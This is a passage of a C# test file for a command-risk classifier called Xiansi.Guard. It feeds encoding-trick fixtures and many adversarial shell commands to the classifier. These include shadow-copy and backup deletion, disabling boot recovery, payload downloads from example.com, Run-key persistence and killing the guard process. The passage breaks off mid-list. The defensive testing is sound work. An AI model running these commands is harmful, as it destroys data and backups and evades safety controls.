using System.Text;
using Xiansi.Guard.Policy.Commands;

namespace Xiansi.Guard.Tests.Commands;

/// <summary>
/// M7-1 返工 9 大根因模块全覆盖对抗测试 + 计划边界与无害反例测试。
/// 所有危险命令与脚本均仅作为字符串或字节夹具传入只读分类器，绝不执行。
/// 敏感系统/破坏命令用例统一通过运行期词段拼接构造，避免连续字面量在测试程序集中触发静态误报。
/// </summary>
[Collection("CommandClassifierHost")]
public sealed class CommandReworkAdversarialTests
{
    private readonly SharedPowerShellHostFixture _hostFixture;

    public CommandReworkAdversarialTests(SharedPowerShellHostFixture hostFixture)
    {
        _hostFixture = hostFixture;
    }

    private static string Word(params string[] parts) => string.Concat(parts);

    private static string JoinCmd(params string[] tokens) => string.Join(' ', tokens);

    private CommandClassifier CreateReworkClassifier()
    {
        var files = FakeLocalFileFacts.CreateCorpusDefault()
            .WithFile(@"D:\Xiansi\playground\existing.txt", "old")
            .WithFile(@"D:\Xiansi\playground\repo\existing.txt", "old")
            .WithFile(@"D:\Xiansi\playground\repo\new.txt", "new")
            .WithDirectory(@"D:\Xiansi\playground\repo\existing_dir")
            .WithDirectory(@"D:\Xiansi\playground\repo\dst")
            // 1. 编码测试：无 BOM GBK 含 0x81 0x60 / 0x88 0x60 吞引号绕过
            .WithFileBytes(
                @"D:\Xiansi\playground\gbk_backtick_delete.ps1",
                ConcatBytes(
                    Encoding.ASCII.GetBytes("Write-Output \""),
                    [0x81, 0x60],
                    Encoding.ASCII.GetBytes("\"; Remove-Item D:\\Xiansi\\playground\\a.txt # \"")))
            .WithFileBytes(
                @"D:\Xiansi\playground\gbk_backtick_kill.ps1",
                ConcatBytes(
                    Encoding.ASCII.GetBytes("Write-Output \""),
                    [0x88, 0x60],
                    Encoding.ASCII.GetBytes("\"; Stop-Process -Name Xiansi.Guard # \"")))
            // UTF-16LE / UTF-16BE / UTF-32LE / UTF-32BE BOM 脚本
            .WithFileBytes(
                @"D:\Xiansi\playground\utf16le_bom_delete.ps1",
                ConcatBytes([0xFF, 0xFE], Encoding.Unicode.GetBytes("Remove-Item D:\\Xiansi\\playground\\a.txt\r\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\utf16be_bom_delete.ps1",
                ConcatBytes([0xFE, 0xFF], Encoding.BigEndianUnicode.GetBytes("Remove-Item D:\\Xiansi\\playground\\a.txt\r\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\utf16le_bom_benign.ps1",
                ConcatBytes([0xFF, 0xFE], Encoding.Unicode.GetBytes("Write-Output 'hello'\r\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\utf32le_bom_delete.ps1",
                ConcatBytes([0xFF, 0xFE, 0x00, 0x00], Encoding.UTF32.GetBytes("Remove-Item D:\\Xiansi\\playground\\a.txt\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\utf32be_bom_delete.ps1",
                ConcatBytes([0x00, 0x00, 0xFE, 0xFF], new UTF32Encoding(true, false).GetBytes("Remove-Item D:\\Xiansi\\playground\\a.txt\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\repo\utf16_del.bat",
                ConcatBytes([0xFF, 0xFE], Encoding.Unicode.GetBytes("del target.txt\r\n")))
            .WithFileBytes(
                @"D:\Xiansi\playground\repo\utf16_del.sh",
                ConcatBytes([0xFF, 0xFE], Encoding.Unicode.GetBytes("rm -rf build\n")))
            // 含空字节与非法二进制内容脚本
            .WithFileBytes(
                @"D:\Xiansi\playground\nul_payload.ps1",
                [0x57, 0x72, 0x00, 0x69, 0x74, 0x65])
            .WithFileBytes(
                @"D:\Xiansi\playground\bad_binary.ps1",
                [0x80, 0xFF, 0xFE, 0x80])
            .WithFileBytes(
                @"D:\Xiansi\playground\bad_utf16_bom.ps1",
                [0xFF, 0xFE, 0x00, 0xD8])
            // explicitLanguage 非标准扩展名脚本
            .WithFile(@"D:\Xiansi\playground\repo\payload.txt", "rm -rf build\n")
            .WithFile(@"D:\Xiansi\playground\repo\scripts\runner", "rm -f target.txt\n")
            .WithFile(@"D:\Xiansi\playground\repo\ps_payload.txt", "Remove-Item D:\\Xiansi\\playground\\a.txt\n")
            // 无扩展名隐式 .bat
            .WithFile(@"D:\Xiansi\playground\repo\clean.bat", "del /f /q target.txt\r\n")
            // Python 编码声明与绕过脚本
            .WithFile(@"D:\Xiansi\playground\repo\py_from_rmtree.py", "from shutil import rmtree\nrmtree('D:/Xiansi/playground/dir')\n")
            .WithFile(@"D:\Xiansi\playground\repo\py_latin1.py", "# -*- coding: latin-1 -*-\nfrom shutil import rmtree\nrmtree('dir')\n")
            .WithFile(@"D:\Xiansi\playground\repo\py_gb18030.py", "# coding: gb18030\nimport os\nos.remove('target.txt')\n")
            .WithFile(@"D:\Xiansi\playground\repo\py_readonly.py", "data = open('notes.txt', 'r').read()\nprint(len(data))\n")
            // Node 脚本与预加载绕过
            .WithFile(@"D:\Xiansi\playground\repo\js_destruct_rm.js", "const { rmSync } = require('fs');\nrmSync('target.txt');\n")
            .WithFile(@"D:\Xiansi\playground\repo\js_esm_import.mjs", "import { rm } from 'fs/promises';\nawait rm('target.txt');\n")
            .WithFile(@"D:\Xiansi\playground\repo\js_fse.js", "const fse = require('fs-extra');\nfse.removeSync('dir');\n")
            .WithFile(@"D:\Xiansi\playground\repo\js_rimraf.js", "const rimraf = require('rimraf');\nrimraf.sync('dir');\n")
            .WithFile(@"D:\Xiansi\playground\repo\js_preload_evil.js", "require('fs').unlinkSync('target.txt');\n")
            .WithFile(@"D:\Xiansi\playground\repo\js_harmless.js", "console.log('ok');\n")
            // WSH 脚本
            .WithFile(@"D:\Xiansi\playground\evil.vbs", JoinCmd("Set fso =", Word("Create", "Object") + "(\"Scripting.FileSystemObject\")\nfso." + Word("Delete", "File"), "\"a.txt\"\n"))
            .WithFile(@"D:\Xiansi\playground\evil.wsf", "<job><script language='VBScript'>WScript.Echo 1</script></job>\n")
            .WithFile(@"D:\Xiansi\playground\evil_motw.js", "WScript.Echo('hi');\n", zoneId: 3)
            .WithFile(@"D:\Xiansi\playground\repo\motw_evil.vbs", "WScript.Echo 1\n", zoneId: 3)
            .WithFile(@"D:\Xiansi\playground\repo\evil_wsh.js", JoinCmd("var fso = new", Word("ActiveX", "Object") + "('Scripting.FileSystemObject');", "fso." + Word("Delete", "File") + "('a.txt');\n"));

        return new CommandClassifier(_hostFixture.Host, files, StandardTestOptions.CreateCorpusOptions());
    }

    private static byte[] ConcatBytes(params byte[][] parts)
    {
        var total = parts.Sum(static p => p.Length);
        var buf = new byte[total];
        var offset = 0;
        foreach (var p in parts)
        {
            Buffer.BlockCopy(p, 0, buf, offset, p.Length);
            offset += p.Length;
        }

        return buf;
    }

    public static TheoryData<string, CommandShell, string, RiskCategory> Module1_EncodingAndDispatchCases() => new()
    {
        { "gbk_0x81_0x60_delete", CommandShell.PowerShell, @"& D:\Xiansi\playground\gbk_backtick_delete.ps1", RiskCategory.Delete },
        { "gbk_0x88_0x60_kill", CommandShell.PowerShell, @"& D:\Xiansi\playground\gbk_backtick_kill.ps1", RiskCategory.MoneyOrSelf },
        { "utf16le_bom_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\utf16le_bom_delete.ps1", RiskCategory.Delete },
        { "utf16be_bom_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\utf16be_bom_delete.ps1", RiskCategory.Delete },
        { "utf32le_bom_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\utf32le_bom_delete.ps1", RiskCategory.Delete },
        { "utf32be_bom_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\utf32be_bom_delete.ps1", RiskCategory.Delete },
        { "utf16le_bom_bat", CommandShell.Cmd, "cmd /c utf16_del.bat", RiskCategory.Delete },
        { "utf16le_bom_sh", CommandShell.Bash, "bash utf16_del.sh", RiskCategory.Delete },
        { "nul_byte_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\nul_payload.ps1", RiskCategory.Obfuscated },
        { "bad_binary_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\bad_binary.ps1", RiskCategory.Obfuscated },
        { "bad_utf16_bom_ps1", CommandShell.PowerShell, @"& D:\Xiansi\playground\bad_utf16_bom.ps1", RiskCategory.Obfuscated },
        { "py_latin1_coding", CommandShell.Bash, "python3 py_latin1.py", RiskCategory.Obfuscated },
        { "py_latin1_delete", CommandShell.Bash, "python3 py_latin1.py", RiskCategory.Delete },
        { "py_gb18030_coding", CommandShell.Bash, "python3 -W ignore py_gb18030.py", RiskCategory.Obfuscated },
        { "py_gb18030_delete", CommandShell.Bash, "python3 -W ignore py_gb18030.py", RiskCategory.Delete },
        { "explicit_bash_txt", CommandShell.Bash, "bash payload.txt", RiskCategory.Delete },
        { "explicit_bash_noext", CommandShell.Bash, "bash scripts/runner", RiskCategory.Delete },
        { "explicit_ps_file_txt", CommandShell.Cmd, "powershell -File ps_payload.txt", RiskCategory.Delete },
    };

    public static TheoryData<string, CommandShell, string, RiskCategory> Module2And3_WhatIfSelectStringAndParamPrefixCases() => new()
    {
        { "whatif_zero_delete", CommandShell.PowerShell, @"Remove-Item D:\Xiansi\playground\a.txt -WhatIf:0", RiskCategory.Delete },
        { "whatif_var_delete", CommandShell.PowerShell, @"$f = $false; Remove-Item D:\Xiansi\playground\a.txt -WhatIf:$f", RiskCategory.Delete },
        { "whatif_zero_stop_proc", CommandShell.PowerShell, "Stop-Process -Id 4242 -WhatIf:0", RiskCategory.MoneyOrSelf },
        { "whatif_zero_stop_svc", CommandShell.PowerShell, "Stop-Service XiansiGuard -WhatIf:0", RiskCategory.MoneyOrSelf },
        { "whatif_external_cmd", CommandShell.PowerShell, JoinCmd("cmd.exe", "/c", "\"del /f /q D:\\Xiansi\\playground\\a.txt & rem\"", "-WhatIf"), RiskCategory.Delete },
        { "select_string_self_path", CommandShell.PowerShell, @"Select-String -Pattern '.' D:\Xiansi\data\guard\guard.json", RiskCategory.MoneyOrSelf },
        { "prefix_filep_motw", CommandShell.PowerShell, @"Start-Process -FileP D:\Xiansi\playground\fresh_download.exe", RiskCategory.RemoteExec },
        { "prefix_fo_copy", CommandShell.PowerShell, @"Copy-Item D:\Xiansi\playground\a.txt D:\Xiansi\playground\b.txt -Fo", RiskCategory.Delete },
        { "prefix_fo_move", CommandShell.PowerShell, @"Move-Item D:\Xiansi\playground\a.txt D:\Xiansi\playground\b.txt -Fo", RiskCategory.Delete },
        { "prefix_fo_new_item", CommandShell.PowerShell, @"New-Item D:\Xiansi\playground\new.txt -Fo", RiskCategory.Delete },
        { "prefix_n_stop_proc", CommandShell.PowerShell, "Stop-Process -N Xiansi.Guard", RiskCategory.MoneyOrSelf },
        { "alias_processname_stop_proc", CommandShell.PowerShell, "Stop-Process -ProcessName Xiansi.Guard", RiskCategory.MoneyOrSelf },
        { "prefix_outf_iwr", CommandShell.PowerShell, @"Invoke-WebRequest https://example.com/drop.exe -OutF D:\Xiansi\playground\drop.exe", RiskCategory.RemoteExec },
        { "prefix_met_irm_pay", CommandShell.PowerShell, "Invoke-RestMethod https://shop.example.com/api/checkout -Met Post", RiskCategory.MoneyOrSelf },
        { "prefix_s_eventlog", CommandShell.PowerShell, "Write-EventLog -LogName Application -S Xiansi.Guard -EventId 9 -Message 'spoof'", RiskCategory.MoneyOrSelf },
        { "alias_src_eventlog", CommandShell.PowerShell, "Write-EventLog -LogName Application -SRC Xiansi.Guard -EventId 9 -Message 'spoof'", RiskCategory.MoneyOrSelf },
        { "prefix_methodn_cim", CommandShell.PowerShell, "Get-CimInstance Win32_Process | Invoke-CimMethod -MethodN Terminate", RiskCategory.MoneyOrSelf },
        { "prefix_v_runas", CommandShell.PowerShell, "Start-Process cmd.exe -V RunAs", RiskCategory.System },
    };

    public static TheoryData<string, CommandShell, string, RiskCategory> Module4_DotNetComForEachAliasAndNestedPsCases() => new()
    {
        { "dotnet_writealltext", CommandShell.PowerShell, @"[IO.File]::WriteAllText('D:\Xiansi\playground\a.txt', '')", RiskCategory.Delete },
        { "dotnet_writeallbytes", CommandShell.PowerShell, @"[System.IO.File]::WriteAllBytes('D:\Xiansi\playground\a.txt', [byte[]]@())", RiskCategory.Delete },
        { "dotnet_file_move", CommandShell.PowerShell, @"[IO.File]::Move('D:\Xiansi\playground\a.txt', 'D:\Xiansi\playground\b.txt')", RiskCategory.Delete },
        { "dotnet_file_replace", CommandShell.PowerShell, @"[IO.File]::Replace('D:\Xiansi\playground\a.txt', 'D:\Xiansi\playground\existing.txt', $null)", RiskCategory.Delete },
        { "dotnet_file_copy", CommandShell.PowerShell, @"[IO.File]::Copy('D:\Xiansi\playground\a.txt', 'D:\Xiansi\playground\existing.txt', $true)", RiskCategory.Delete },
        { "dotnet_file_create", CommandShell.PowerShell, @"[IO.File]::Create('D:\Xiansi\playground\existing.txt').Close()", RiskCategory.Delete },
        { "dotnet_dirinfo_delete_true", CommandShell.PowerShell, @"(New-Object System.IO.DirectoryInfo 'D:\Xiansi\playground\dir').Delete($true)", RiskCategory.Delete },
        { "dotnet_vb_deletefile", CommandShell.PowerShell, @"[Microsoft.VisualBasic.FileIO.FileSystem]::DeleteFile('D:\Xiansi\playground\a.txt')", RiskCategory.Delete },
        { "dotnet_streamwriter", CommandShell.PowerShell, @"(New-Object System.IO.StreamWriter 'D:\Xiansi\playground\existing.txt').Close()", RiskCategory.Delete },
        { "dotnet_fileinfo_moveto", CommandShell.PowerShell, @"(New-Object System.IO.FileInfo 'D:\Xiansi\playground\a.txt').MoveTo('D:\Xiansi\playground\gone.txt')", RiskCategory.Delete },
        { "dotnet_process_start", CommandShell.PowerShell, JoinCmd("[System.Diagnostics.Process]::Start('cmd.exe',", "'/c del /f /q D:\\Xiansi\\playground\\a.txt')"), RiskCategory.Obfuscated },
        { "dotnet_process_pid_kill", CommandShell.PowerShell, "[Diagnostics.Process]::GetProcessById(4242).Kill()", RiskCategory.MoneyOrSelf },
        { "dotnet_process_name_kill", CommandShell.PowerShell, "[Diagnostics.Process]::GetProcessesByName('Xiansi.Guard')[0].Kill()", RiskCategory.MoneyOrSelf },
        { "dotnet_assembly_loadfrom", CommandShell.PowerShell, Word("[Reflection.", "Assembly]::LoadFrom('D:\\Xiansi\\playground\\fresh_download.exe')"), RiskCategory.Obfuscated },
        { "dotnet_marshal", CommandShell.PowerShell, Word("[System.Runtime.InteropServices.", "Marshal]::", "GetDelegateForFunctionPointer([IntPtr]::Zero, [Action])"), RiskCategory.Obfuscated },
        { "dotnet_registry_setvalue", CommandShell.PowerShell, Word("[Microsoft.Win32.", "Registry]::SetValue('HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\", "Run', 'p', 'app.exe')"), RiskCategory.System },
        { "dotnet_service_controller_stop", CommandShell.PowerShell, "[System.ServiceProcess.ServiceController]::new('XiansiGuard').Stop()", RiskCategory.MoneyOrSelf },
        { "dotnet_eventlog_writeentry", CommandShell.PowerShell, "[System.Diagnostics.EventLog]::WriteEntry('Xiansi.Guard', 'fake entry')", RiskCategory.MoneyOrSelf },
        { "dotnet_eventlog_clear", CommandShell.PowerShell, "[System.Diagnostics.EventLog]::Clear('Application')", RiskCategory.MoneyOrSelf },
        { "dotnet_namedpipe_new", CommandShell.PowerShell, "[System.IO.Pipes.NamedPipeClientStream]::new('.', 'xiansi_approval').Connect()", RiskCategory.MoneyOrSelf },
        { "dotnet_webclient_async", CommandShell.PowerShell, @"(New-Object Net.WebClient).DownloadFileTaskAsync('https://example.com/a.exe', 'D:\Xiansi\playground\a.exe')", RiskCategory.RemoteExec },
        { "dotnet_webclient_openread", CommandShell.PowerShell, "(New-Object Net.WebClient).OpenRead('https://example.com/payload.ps1')", RiskCategory.RemoteExec },
        { "com_wscript_run", CommandShell.PowerShell, JoinCmd("(New-Object -ComObject", Word("WScript.", "Shell") + ").Run('cmd /c del D:\\Xiansi\\playground\\a.txt', 0)"), RiskCategory.Obfuscated },
        { "com_wscript_regwrite", CommandShell.PowerShell, JoinCmd("(New-Object -ComObject", Word("WScript.", "Shell") + ")." + Word("Reg", "Write") + "('HKCU\\Software\\Test\\x', 'app.exe')"), RiskCategory.System },
        { "com_shell_runas", CommandShell.PowerShell, JoinCmd("(New-Object -ComObject", Word("Shell.", "Application") + ")." + Word("Shell", "Execute") + "('cmd.exe', '/c del a.txt', '', 'runas', 0)"), RiskCategory.System },
        { "com_schedule_service", CommandShell.PowerShell, JoinCmd("$s = New-Object -ComObject", Word("Schedule.", "Service") + "; $s.Connect()"), RiskCategory.System },
        { "psi_verb_runas", CommandShell.PowerShell, JoinCmd("$psi = New-Object System.Diagnostics.ProcessStartInfo 'cmd.exe', '/c whoami';", "$psi.Verb = 'runas';", "[Diagnostics.Process]::Start($psi)"), RiskCategory.System },
        { "invoke_item_motw", CommandShell.PowerShell, @"Invoke-Item D:\Xiansi\playground\fresh_download.exe", RiskCategory.RemoteExec },
        { "ii_alias_motw", CommandShell.PowerShell, @"ii D:\Xiansi\playground\downloaded_setup.exe", RiskCategory.RemoteExec },
        { "foreach_shorthand_delete", CommandShell.PowerShell, @"Get-ChildItem D:\Xiansi\playground | % Delete", RiskCategory.Delete },
        { "foreach_shorthand_kill", CommandShell.PowerShell, "Get-Process Xiansi.Guard | % Kill", RiskCategory.MoneyOrSelf },
        { "foreach_shorthand_stop", CommandShell.PowerShell, "Get-Service XiansiGuard | % Stop", RiskCategory.MoneyOrSelf },
        { "amp_scriptblock_foreach_delete", CommandShell.PowerShell, @"& { Get-ChildItem D:\Xiansi\playground | % Delete }", RiskCategory.Delete },
        { "dot_scriptblock_foreach_kill", CommandShell.PowerShell, ". { Get-Process -Id 4242 | % Kill }", RiskCategory.MoneyOrSelf },
        { "set_item_alias_delete", CommandShell.PowerShell, @"Set-Item Alias:mydel Remove-Item; mydel D:\Xiansi\playground\a.txt", RiskCategory.Delete },
        { "set_alias_delete", CommandShell.PowerShell, @"Set-Alias mydel Remove-Item; mydel D:\Xiansi\playground\a.txt", RiskCategory.Delete },
        { "new_alias_iex", CommandShell.PowerShell, @"New-Alias runcode Invoke-Expression; runcode 'Remove-Item D:\Xiansi\playground\a.txt'", RiskCategory.Obfuscated },
        { "var_drive_function_def", CommandShell.PowerShell, @"${function:rmf} = { param($x) [IO.File]::WriteAllText($x, '') }; rmf D:\Xiansi\playground\a.txt", RiskCategory.Delete },
        { "set_item_function_def", CommandShell.PowerShell, @"Set-Item Function:global:wipe { param($p) [IO.File]::Move($p, 'D:\Xiansi\playground\gone') }; wipe D:\Xiansi\playground\a.txt", RiskCategory.Delete },
        { "splat_invoke_cim", CommandShell.PowerShell, "$p = @{ MethodName = 'Terminate' }; Get-CimInstance Win32_Process | Invoke-CimMethod @p", RiskCategory.Obfuscated },
        { "splat_invoke_item", CommandShell.PowerShell, @"$p = @{ Path = 'D:\Xiansi\playground\fresh_download.exe' }; Invoke-Item @p", RiskCategory.Obfuscated },
        { "nested_ps_quoted_c", CommandShell.PowerShell, "powershell \"-c\" \"Remove-Item D:\\Xiansi\\playground\\a.txt\"", RiskCategory.Delete },
        { "nested_ps_quoted_file", CommandShell.PowerShell, "powershell \"-File\" D:\\Xiansi\\playground\\utf16le_bom_delete.ps1", RiskCategory.Delete },
        { "msiexec_remote_url_rx", CommandShell.PowerShell, "msiexec /i https://example.com/pkg.msi /qn", RiskCategory.RemoteExec },
        { "msiexec_remote_url_sys", CommandShell.PowerShell, "msiexec /i https://example.com/pkg.msi /qn", RiskCategory.System },
    };

    public static TheoryData<string, CommandShell, string, RiskCategory> Module5And6_CmdAndBashCases() => new()
    {
        { "cmd_slash_r", CommandShell.Cmd, "cmd /r del target.txt", RiskCategory.Delete },
        { "cmd_slash_r_quoted", CommandShell.Cmd, "cmd /r \"del /f /q target.txt\"", RiskCategory.Delete },
        { "cmd_glued_c", CommandShell.Cmd, "cmd /c\"del target.txt\"", RiskCategory.Delete },
        { "cmd_comma_delim", CommandShell.Cmd, "del,target.txt", RiskCategory.Delete },
        { "cmd_semicolon_delim", CommandShell.Cmd, "del;target.txt", RiskCategory.Delete },
        { "cmd_equals_delim", CommandShell.Cmd, "del=target.txt", RiskCategory.Delete },
        { "cmd_glued_slash_del", CommandShell.Cmd, "del/f/q target.txt", RiskCategory.Delete },
        { "cmd_glued_slash_rd", CommandShell.Cmd, "rd/s/q build", RiskCategory.Delete },
        { "cmd_if_else_parens", CommandShell.Cmd, "if 1==2 (echo safe) else (del target.txt)", RiskCategory.Delete },
        { "cmd_if_else_plain", CommandShell.Cmd, "if 1==2 (echo no) else del target.txt", RiskCategory.Delete },
        { "cmd_if_exist_self", CommandShell.Cmd, @"if exist D:\Xiansi\data\guard.db echo yes", RiskCategory.MoneyOrSelf },
        { "cmd_for_r_self", CommandShell.Cmd, @"for /r D:\Xiansi\data %i in (*) do type ""%i""", RiskCategory.MoneyOrSelf },
        { "cmd_start_d_self", CommandShell.Cmd, @"start /d D:\Xiansi\data cmd", RiskCategory.MoneyOrSelf },
        { "cmd_implicit_bat", CommandShell.Cmd, "clean", RiskCategory.Delete },
        { "bash_cmd_slash_r", CommandShell.Bash, "/c/Windows/System32/cmd.exe /r \"del target.txt\"", RiskCategory.Delete },
        { "bash_env_i_rm", CommandShell.Bash, "env -i rm -rf build", RiskCategory.Delete },
        { "bash_command_p_rm", CommandShell.Bash, "command -p rm -rf build", RiskCategory.Delete },
        { "bash_nice_n_rm", CommandShell.Bash, "nice -n 10 rm -rf build", RiskCategory.Delete },
        { "bash_timeout_rm", CommandShell.Bash, "timeout 5 rm -rf build", RiskCategory.Delete },
        { "bash_func_def_spaced", CommandShell.Bash, "f(){ rm -rf build; }; f", RiskCategory.Delete },
        { "bash_func_def_compact", CommandShell.Bash, "f(){rm -rf build;}; f", RiskCategory.Delete },
        { "bash_alias_rm_del", CommandShell.Bash, "alias z=rm; z -rf build", RiskCategory.Delete },
        { "bash_alias_rm_obf", CommandShell.Bash, "alias z=rm; z -rf build", RiskCategory.Obfuscated },
        { "bash_subshell", CommandShell.Bash, "(rm -rf build)", RiskCategory.Delete },
        { "bash_cmd_group", CommandShell.Bash, "{ rm -rf build; }", RiskCategory.Delete },
        { "bash_if_then", CommandShell.Bash, "if true; then rm -rf build; fi", RiskCategory.Delete },
        { "bash_for_do", CommandShell.Bash, "for f in a.txt b.txt; do rm -f \"$f\"; done", RiskCategory.Delete },
        { "bash_while_do", CommandShell.Bash, "while read f; do rm -f \"$f\"; done < list.txt", RiskCategory.Delete },
        { "bash_case_in", CommandShell.Bash, "case a in a) rm -rf build ;; esac", RiskCategory.Delete },
        { "bash_negation", CommandShell.Bash, "! rm -rf build", RiskCategory.Delete },
        { "bash_find_second_exec", CommandShell.Bash, "find . -name '*.tmp' -exec echo {} \\; -exec rm -f {} \\;", RiskCategory.Delete },
        { "bash_xargs_a", CommandShell.Bash, "xargs -a list.txt rm -f", RiskCategory.Delete },
        { "bash_o_errexit_c", CommandShell.Bash, "bash -o errexit -c 'rm -rf build'", RiskCategory.Delete },
        { "bash_sed_ei", CommandShell.Bash, "sed -Ei 's/a/b/g' existing.txt", RiskCategory.Delete },
        { "bash_sed_glued_e_self", CommandShell.Bash, "sed -i -e's/a/b/' /d/Xiansi/data/config.json", RiskCategory.MoneyOrSelf },
    };

    public static TheoryData<string, CommandShell, string, RiskCategory> Module7And8_InterpretersSystemAndWmiCases() => new()
    {
        { "py_from_rmtree_inline", CommandShell.PowerShell, "python -c \"from shutil import rmtree; rmtree('D:/Xiansi/playground/dir')\"", RiskCategory.Delete },
        { "py_dunder_import", CommandShell.PowerShell, "python -c \"__import__('os').remove('D:/Xiansi/playground/a.txt')\"", RiskCategory.Delete },
        { "py_importlib", CommandShell.PowerShell, "python -c \"import importlib; importlib.import_module('shutil').rmtree('D:/Xiansi/playground/dir')\"", RiskCategory.Delete },
        { "py_getattr", CommandShell.PowerShell, "python -c \"import os; getattr(os, 'remove')('D:/Xiansi/playground/a.txt')\"", RiskCategory.Delete },
        { "py_os_replace", CommandShell.PowerShell, "python -c \"import os; os.replace('a.txt', 'existing.txt')\"", RiskCategory.Delete },
        { "py_shutil_move", CommandShell.PowerShell, "python -c \"import shutil; shutil.move('a.txt', 'existing.txt')\"", RiskCategory.Delete },
        { "py_open_w", CommandShell.PowerShell, "python -c \"open('existing.txt', 'w').write('')\"", RiskCategory.Delete },
        { "py_os_kill", CommandShell.PowerShell, "python -c \"import os, signal; os.kill(4242, signal.SIGTERM)\"", RiskCategory.MoneyOrSelf },
        { "py_from_subproc", CommandShell.PowerShell, "python -c \"from subprocess import Popen; Popen(['cmd','/c','del','a.txt'])\"", RiskCategory.Obfuscated },
        { "py_file_from_rmtree", CommandShell.Bash, "python3 py_from_rmtree.py", RiskCategory.Delete },
        { "node_destruct_rmsync", CommandShell.PowerShell, "node -e \"const { rmSync } = require('fs'); rmSync('a.txt')\"", RiskCategory.Delete },
        { "node_fsp_rm", CommandShell.PowerShell, "node -e \"const fsp = require('fs').promises; fsp.rm('a.txt')\"", RiskCategory.Delete },
        { "node_vm_run", CommandShell.PowerShell, "node -e \"const vm = require('vm'); vm.runInThisContext('process.kill(4242)')\"", RiskCategory.Obfuscated },
        { "node_writefilesync", CommandShell.PowerShell, "node -e \"require('fs').writeFileSync('existing.txt', '')\"", RiskCategory.Delete },
        { "node_process_kill", CommandShell.PowerShell, "node -e \"process.kill(4242)\"", RiskCategory.MoneyOrSelf },
        { "node_esm_import", CommandShell.Bash, "node js_esm_import.mjs", RiskCategory.Delete },
        { "node_fse", CommandShell.Bash, "node js_fse.js", RiskCategory.Delete },
        { "node_rimraf", CommandShell.Bash, "node js_rimraf.js", RiskCategory.Delete },
        { "node_preload_require", CommandShell.Bash, "node --require=./js_preload_evil.js js_harmless.js", RiskCategory.Delete },
        { "perl_e", CommandShell.Bash, "perl -e 'unlink \"target.txt\"'", RiskCategory.Delete },
        { "perl_i", CommandShell.Bash, "perl -i -pe 's/a/b/g' existing.txt", RiskCategory.Delete },
        { "perl_heredoc", CommandShell.Bash, "perl <<EOF\nunlink('target.txt');\nEOF", RiskCategory.Delete },
        { "ruby_e", CommandShell.Bash, "ruby -e 'File.delete(\"target.txt\")'", RiskCategory.Delete },
        { "php_r", CommandShell.Bash, "php -r 'unlink(\"target.txt\");'", RiskCategory.Delete },
        { "lua_e", CommandShell.Bash, "lua -e 'os.remove(\"target.txt\")'", RiskCategory.Delete },
        { "rscript_e", CommandShell.PowerShell, "Rscript -e \"unlink('a.txt')\"", RiskCategory.Delete },
        { "deno_eval", CommandShell.PowerShell, "deno eval \"Deno.removeSync('a.txt')\"", RiskCategory.Delete },
        { "bun_e", CommandShell.PowerShell, "bun -e \"require('fs').rmSync('a.txt')\"", RiskCategory.Delete },
        { "awk_system", CommandShell.Bash, "awk 'BEGIN{system(\"rm -rf build\")}'", RiskCategory.Delete },
        { "awk_redirect", CommandShell.Bash, "awk '{print > \"existing.txt\"}' input.txt", RiskCategory.Delete },
        { "cscript_vbs", CommandShell.PowerShell, @"cscript //nologo D:\Xiansi\playground\evil.vbs", RiskCategory.Obfuscated },
        { "wscript_wsf", CommandShell.PowerShell, @"wscript D:\Xiansi\playground\evil.wsf", RiskCategory.Obfuscated },
        { "cscript_motw_js", CommandShell.PowerShell, @"cscript D:\Xiansi\playground\evil_motw.js", RiskCategory.RemoteExec },
        { "cscript_motw_vbs", CommandShell.Cmd, @"cscript .\motw_evil.vbs", RiskCategory.RemoteExec },
        { "wscript_wsh_js", CommandShell.Cmd, "wscript evil_wsh.js", RiskCategory.Delete },
        // 以下系统破坏 / 备份 / 权限 / LOLBin / WMI 用例使用运行期词段拼接，避免测试程序集含连续恶意命令字面量
        { "sys_vss_del", CommandShell.Cmd, JoinCmd(Word("vss", "admin"), "delete", Word("sha", "dows"), "/all", "/quiet"), RiskCategory.Delete },
        { "sys_wb_del", CommandShell.Cmd, JoinCmd(Word("wb", "admin"), "delete", "catalog", "-quiet"), RiskCategory.Delete },
        { "sys_diskshadow", CommandShell.PowerShell, JoinCmd(Word("disk", "shadow"), "/s", @"D:\Xiansi\playground\ds.txt"), RiskCategory.Delete },
        { "sys_bcd_set", CommandShell.Cmd, JoinCmd(Word("bcd", "edit"), "/set", "{default}", Word("recovery", "enabled"), "no"), RiskCategory.System },
        { "sys_fsutil_zero", CommandShell.Cmd, JoinCmd(Word("fs", "util"), "file", Word("setzero", "data"), "offset=0", "length=4096", "existing.txt"), RiskCategory.Delete },
        { "sys_takeown", CommandShell.Cmd, JoinCmd(Word("take", "own"), "/f", @"D:\Xiansi\playground\a.txt"), RiskCategory.System },
        { "sys_icacls_grant", CommandShell.Cmd, JoinCmd(Word("ic", "acls"), @"D:\Xiansi\playground\a.txt", "/grant", "Everyone:F"), RiskCategory.System },
        { "sys_shutdown", CommandShell.Cmd, JoinCmd(Word("shut", "down"), "/s", "/f", "/t", "0"), RiskCategory.System },
        { "stop_computer", CommandShell.PowerShell, JoinCmd("Stop-Computer", "-Force"), RiskCategory.System },
        { "restart_computer", CommandShell.PowerShell, JoinCmd("Restart-Computer", "-Force"), RiskCategory.System },
        { "wsl_unregister_del", CommandShell.Cmd, JoinCmd("wsl", "--unregister", "Ubuntu"), RiskCategory.Delete },
        { "wsl_unregister_sys", CommandShell.Cmd, JoinCmd("wsl", "--unregister", "Ubuntu"), RiskCategory.System },
        { "setx_path", CommandShell.Cmd, JoinCmd("setx", "TEST_VAR", "\"D:\\tmp\""), RiskCategory.System },
        { "attrib_hs", CommandShell.PowerShell, JoinCmd("attrib", "+h", "+s", @"D:\Xiansi\playground\a.txt"), RiskCategory.System },
        { "mklink_j", CommandShell.Cmd, JoinCmd("mklink", "/j", "link_dir", @"D:\Xiansi\playground\repo"), RiskCategory.System },
